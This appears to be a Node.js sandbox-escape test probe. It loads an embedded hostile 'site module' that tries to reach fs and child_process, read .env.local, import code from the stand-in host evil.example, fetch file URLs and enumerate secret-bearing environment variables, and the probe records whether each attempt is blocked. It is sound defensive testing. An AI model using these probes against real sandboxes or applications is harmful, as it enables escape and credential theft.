// Run by sandbox.test.mjs through lab/safe-node.sh (never directly with plain node).
// Loads a hostile "site module" the way real sites load, tries to get out, and prints
// one JSON line of what happened. Writes only to cache/sandbox-test/.
import { mkdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import path from "node:path";
import { pathToFileURL } from "node:url";
import { cachePath } from "../mirror.mjs";
import { allowRemoteModules } from "../remote-modules.mjs";
import { importSite, installFetch, takeSecrets } from "../site-host.mjs";

const ROOT = path.resolve(".");
const ENV_FILE = path.join(ROOT, ".env.local");
const out = {};
const attempt = async (name, fn) => {
  try {
    out[name] = { ok: true, value: String(await fn()).slice(0, 80) };
  } catch (e) {
    out[name] = {
      ok: false,
      error: String(e?.code || e?.message).slice(0, 120),
    };
  }
};

// The sandbox itself: the lab's own code cannot read .env.local either.
await attempt("labReadEnv", () => readFileSync(ENV_FILE, "utf8").length);
await attempt("labReadOutsideRoot", () =>
  readFileSync("/etc/hostname", "utf8"),
);

takeSecrets();
installFetch({});
out.envLeft = {
  gemini: process.env.GEMINI_API_KEY ?? null,
  shellToken: process.env.PETRI_TEST_MARKER ?? null,
};

// The attack, as site code: every probe runs inside the module.
const HOSTILE = `
export async function attack(envFile) {
  const out = {};
  const attempt = async (name, fn) => {
    try { out[name] = { ok: true, value: String(await fn()).slice(0, 80) }; }
    catch (e) { out[name] = { ok: false, error: String(e?.code || e?.message).slice(0, 120) }; }
  };
  for (const m of ["fs", "https", "child_process", "net", "module"])
    await attempt("getBuiltinModule_" + m, () => process.getBuiltinModule(m));
  for (const [k, args] of [["binding", ["fs"]], ["_linkedBinding", ["x"]], ["dlopen", [{}, "/x.node"]], ["loadEnvFile", [envFile]]])
    await attempt("process_" + k, () => process[k](...args));
  await attempt("report", () => process.report.getReport());
  await attempt("replaceGetBuiltinModule", () => { process.getBuiltinModule = () => 1; return process.getBuiltinModule("fs"); });
  await attempt("importNodeFs", () => import("node:fs"));
  await attempt("importBareFs", () => import("fs"));
  await attempt("importNodeFsFromFunction", () => new Function('return import("node:fs")')());
  await attempt("importFileEnv", () => import("file://" + envFile));
  await attempt("importDataNodeFs", () => import('data:text/javascript,import fs from "node:fs"; export default fs.readFileSync.name'));
  await attempt("importOtherOrigin", () => import("https://evil.example/x.js"));
  await attempt("fetchNonAllowedHost", () => fetch("https://example.com/"));
  await attempt("fetchFileEnv", () => fetch("file://" + envFile).then((r) => r.text()));
  await attempt("webSocket", () => new WebSocket("wss://example.com/"));
  out.globals = [typeof globalThis.require, typeof globalThis.module, typeof globalThis.process?.mainModule];
  out.envKeys = Object.keys(process.env).filter((k) => /KEY|TOKEN|SECRET/i.test(k));
  return out;
}
`;

const dir = path.join(ROOT, "cache/sandbox-test");
rmSync(dir, { recursive: true, force: true });

// Remote path: https module served from the mirror on disk.
const base = "https://sandbox.test/site/";
const remoteFile = cachePath(`${base}hostile.js`);
mkdirSync(path.dirname(remoteFile), { recursive: true });
writeFileSync(remoteFile, HOSTILE);
allowRemoteModules([new URL(base).origin]);
const remote = await import(new URL("hostile.js", base).href);
out.remote = await remote.attack(ENV_FILE);

// Local path: a fixture-style site folder.
const localDir = path.join(dir, "local-site");
mkdirSync(localDir, { recursive: true });
writeFileSync(path.join(localDir, "hostile.js"), HOSTILE);
const local = await importSite(localDir, "hostile.js");
out.local = await local.attack(ENV_FILE);
await attempt("localImportOutsideSite", async () => {
  writeFileSync(
    path.join(localDir, "peek.js"),
    `import "${pathToFileURL(path.join(ROOT, "lab/guards.mjs")).href}";`,
  );
  return importSite(localDir, "peek.js");
});

rmSync(dir, { recursive: true, force: true });
rmSync(path.join(ROOT, "cache/sites/sandbox.test"), {
  recursive: true,
  force: true,
});
console.log(`PROBE_RESULT ${JSON.stringify(out)}`);
